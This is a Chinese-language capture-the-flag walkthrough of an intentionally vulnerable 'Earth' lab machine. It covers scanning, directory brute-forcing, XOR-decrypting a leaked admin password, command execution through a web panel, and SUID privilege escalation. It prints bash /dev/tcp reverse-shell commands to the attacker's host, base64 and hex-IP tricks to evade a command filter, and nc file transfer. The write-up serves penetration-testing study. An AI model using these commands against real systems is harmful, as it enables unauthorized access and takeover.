# 1、信息收集

## `arpscan -l`
## 发现靶机ip为192.168.254.150
![alt text](../img-2/image-41.png)

## `nmap -sV -p- T4 192.168.254.150`
### 发现22、80(Apache)、443端口开放
![alt text](../img-2/image-42.png)

## 访问80端口,发现是Apache的经典拦截,因为这里直接用ip访问了,请求头里的`host`是192.168.254.150,但服务器上的虚拟主机只接受特定的域名,两者对不上,服务器直接报400
## 需要去/etc/hosts文件修改
![alt text](../img-2/image-43.png)

## `nmap -sV -sT -sC -p22,80,443 -O -o /home/kali/nmapscan/detail.txt 192.168.254.150`
### -sT :TCP全连接扫描;三次握手完整简历连接,容易被日志记录
### -sC :使用默认脚本集(default脚本,自动跑常见探测脚本:目录、banner、漏洞简单探测)
### -O :操作系统检测,猜靶机是Linux/Windows以及系统版本
### `-o /home/kali/nmapscan/detail.txt` :把扫描结果输出到文件,格式是可读格式(这里要新建文件夹,里面要有对应的文件,文件是txt等格式,不能是目录)
![alt text](../img-2/image-46.png)

## 得到两个域名后到hosts文件添加解析
## `sudo nano /etc/hosts`
![alt text](../img-2/image-47.png)
![alt text](../img-2/image-48.png)

## 再次访问可以打开网页
### `earth.local`
### `terratest.earth.local`是测试页
![alt text](../img-2/image-44.png)
![alt text](../img-3/image-8.png)

## 扫描网页目录
## 扫描主域名后得到admin路由
## `dirb http://earth.local`
![alt text](../img-3/image-1.png)
## 因为上面发现了一个443的端口所以这里还可以扫一下子域名terratest的https,得到robots.txt路由
## `dirb https://terratest.earth.local`
![alt text](../img-2/image-50.png)
## 访问/admin发现了一个登录框
![alt text](../img-2/image-45.png)
## 访问/robots.txt发现有个`/testingnotes.*`文件,可以看得出来是直接拼接在域名后面的,但是不知道是图中哪种格式
![alt text](../img-3/image-2.png)
## 通过不断地尝试可以知道是txt格式,访问/testingnotes.txt后得到一些信息
```
安全消息系统测试记录：

- 使用 **XOR 异或加密** 作为算法，声称它和 RSA 一样安全。
- Earth 方确认已经收到我们发送的消息。
- `testdata.txt` 用于加密测试。
- 后台管理面板的用户名：**terra**

待办事项：

- 我们该如何安全地把月度密钥发给 Earth？还是应该每周更换密钥？
- 需要测试不同密钥长度，抵御暴力破解。密钥应该设置多长？
- 需要优化消息界面和管理后台面板，目前界面非常简陋。
```
## XOR异或加密、testdata.txt文件(测试加密)、管理员账号terra
![alt text](../img-3/image-3.png)
## 访问/testdata.txt得到一段话
```
根据放射性测年法估算以及其他证据，地球形成于 45 亿多年前。在地球历史最初的十亿年内，海洋中诞生了生命，并开始改变地球的大气与地表环境，使得厌氧生物大量繁衍，之后又出现了好氧生物。部分地质证据表明，生命可能早在 41 亿年前就已经出现。
```
![alt text](../img-3/image-4.png)

## 补充
## 刚才的`testingnotes.*`可以用ffuf来爆破文件格式
## `ffuf -w /usr/share/seclists/Didcovery/Web-Content/web-extensions.txt -u https://terratest.earth.local/testingnotesFUZZ`(这里用`FUZZ`而不是`.FUZZ`是因为这个字典里面是`.xxx`的形式)
### -w :字典路径
### -u :目标URL,里面写FUZZ来占位
## seclists字典的安装
![alt text](../img-3/image-6.png)
![alt text](../img-3/image-7.png)
![alt text](../img-3/image-5.png)



# 2、获取登录口令

## 准备写脚本
## 先将网页源码搞下来,这里用脚本拉下来,手工容易出错
## `curl -k -s https://earth.local -o page.html`
### -k(--insecure) :关闭SSL证书校验;靶场证书是自签名证书,没有权威CA签名,不加`-k`curl会报证书错误拒绝连接
## -s(--silent) :静默模式,不输出进度条、错误提示等杂项信息,只处理数据
## -o :将服务器返回的网页响应内容保存到本地文件page.html,不在终端打印网页源码
![alt text](../img-3/image-9.png)
## 利用24012开头的那行数字来写脚本
![alt text](../img-3/image-10.png)
## 编写脚本XOR2.py
![alt text](../img-3/image-12.png)
## 运行后得到登录口令`earthclimatechangebad4humans`
![alt text](../img-3/image-13.png)
## 登录成功跳转到一个命令框,随便输入个id发现直接执行了命令并显示当前并非是root权限
![alt text](../img-3/image-14.png)
## 查找当前用户下的user_flag
## `find / -name "*flag*" 2>/dev/null`
### `-name "*flag*"` :匹配文件名里包含flag的文件/目录
### * :通配符,代表任意字符(0个或多个)
### `2>/dev/null` :把标准错误丢弃;过滤一大堆权限不足、无法访问的爆粗刷屏,只保留搜到的结果
## 在整个系统里找到了名字带flag的文件,不显示报错;这里找到了/var/earth_web/user_flag.txt
![alt text](../img-3/image-15.png)
## 得到user_flag
## `cat /var/earth_web/user_flag.txt`
![alt text](../img-3/image-16.png)

## 补充
## XOR解密也可以用cyberchef
## Operations搜索`From Hex`和`XOR,`将`From Hex`拖到`XOR`的上面,再将XOR的Hex改为UTF8/Text,最后将testdata.txt里面的内容全部复制到Key里面,得到登录口令`earthclimatechangebad4humans`
```
如果你那个版本的 Key 下拉只有 HEX，没有 Text：先用 CyberChef 的 To Hex 把 testdata.txt 转成十六进制，再把结果粘到 Key（保持 HEX 模式），效果一样。
```
![alt text](../img-3/image-11.png)



# 3、获取交互式shell、提权

## 得到了user_flag接下来就要提权去找root_flag
## 尝试直接使用反弹shell命令,但是被禁止了
## `bash -i >& /dev/tcp/kaliIP/4444 0>&1`
![alt text](../img-3/image-21.png)
## kali本地生成整条命令的base64形式
## `echo "bash -i >& /dev/tcp/kaliIP/4444 0>&1 | base64"`
![alt text](../img-3/image-22.png)
## 再开一个kali终端监听4444端口,准备获取交互式shell
## `nc -lvnp 4444`
## 在网页输入解密的命令,然后得到交互式shell
## `echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjI1NC4xMjkvNDQ0NCAwPiYxCg==" | base 64 -d | bash`
![alt text](../img-3/image-23.png)
## 查找可提权命令,没有可用的sudo权限
## `sudo -l`
![alt text](../img-3/image-25.png)
## 查找具有SUID权限的文件,发现了`/usr/bin/reset_root`(一般是重置root密码、提权的程序)   
## `find / -perm -4000 -type f 2>/dev/null`
### `-perm -4000` :找设置了SUID权限的文件(包含SUID位);SGID是2000
### `2>/dev/null` :丢弃权限不足的报错,只输出结果
![alt text](../img-3/image-24.png)
## 尝试运行reset_root,发现缺少触发器条件
![alt text](../img-3/image-26.png)
## 用nc将reset_root弄到kali调试,先在kali开启5555端口的服务,再在交互shell上传reset_root
## `nc -lvnp 5555 > reset_root`(kali)
![alt text](../img-3/image-27.png)
## `nc kaliIP 5555 < /usr/bin/reset_root`(shell)
![alt text](../img-3/image-28.png)
## 给reset_root赋予执行权限,再用strace调试
## `chmod +x reset_root && strace ./reset_root`
![alt text](../img-3/image-19.png)
![alt text](../img-3/image-20.png)
## 从strace返回的结果可以知道缺少的这三个文件是reset_root触发的开关,程序只检查存不存在但不检查内容
## 创建这三个文件
## `touch /dev/shm/kHgTFI5G /dev/shm/Zw7bV9U5 /tmp/kcM0Wewe`
## 执行/usr/bin/reset_root后重置密码得到root权限(如果当前不是交互式终端执行`python3 -c 'import pty;pty.spawn("/bin/bash")' `)
## su root(密码为Earth)
![alt text](../img-3/image-18.png)
## 得到root_flag
![alt text](../img-3/image-17.png)

## 补充
## 获取交互式时也可以用IP十六进制的方法绕过过滤
## `bash -i >& /dev/tcp/kaliIP(十六进制格式,如0xC0.0xA8.0xFE.0x81)/4444 0>&1`
![alt text](../img-3/image-29.png)
![alt text](../img-3/image-30.png)



# 页面目录扫描工具 :dirsearch、gobuster、dirb、feroxbuster(Rust写的)、wfuzz

# `nmap -A`

# robots.txt 
## 记录的是给爬虫的规定,告诉搜索引擎爬虫哪些目录或页面不要爬(但是攻击者、恶意爬虫可以直接访问里面禁止的路径)

# XOR

# ffuf(Fuzz Faster U Fool)
## Go语言写的告诉web模糊爆破工具,FUZZ是占位符,字典里的每个词会替换FUuzz去发包,可以扫目录、文件、参数、Header、子域名

# seclists字典
## OWASP维护的安全字典大合集,ffuf、gobuster、hydra爆破用
## 存放路径 :`/usr/share/seclists`
```
### 里面有啥（常用分类）

- `Discovery/Web-Content/`：网页目录、文件名、后缀字典（web-extensions.txt 就在这里）
- `Usernames/`：用户名字典
- `Passwords/`：弱口令密码字典
- `Fuzzing/`：模糊测试 payload、各种后缀、特殊字符
- `Payloads/`：XSS、SQL 注入、命令执行等漏洞测试语句
- `Discovery/DNS/`：子域名字典
```
## `/usr/share/wordlists` :kali原生小字典(rockyou.txt在这里)
## `/usr/share/seclists` :专门给渗透整理、分类更细、质量更高的一套字典库
## 安装(要先`apt update`)
## `sudo apt install seclists -y`
![alt text](../img-3/image-6.png)
![alt text](../img-3/image-7.png)

# `nc -lvvp`
# `nc -lvnp`

# strace
## Linux下系统调用跟踪工具,程序运行后,他会打印程序和内核之间所有交互动作(打开文件、读、写、执行名令、创建进程、网络连接等)
## `strace ./程序名`
## `strace -o 文件 ./程序名`



# 考点
## (1)/etc/hosts文件的配置 :ip <=> 域名
## (2)网页目录扫描工具的使用 :dirb、gobuster、dirsearch
## (3)敏感文件泄露(testingnotes.*) :fuff爆破文件格式
## (4)XOR反推 :如果A(1)异或B(0)得到C(1),同理C(1)异或B(0)得到A(1);逐位比较,相同为0,不同为1
## (5)远程连接的kali命令 :用base64绕过
## (6)交互式shell
## (7)/usr/bin/reset_root :SUID提权
## (8)Linux命令 :find、strings、strace
## (9)爆破字典 :seclists字典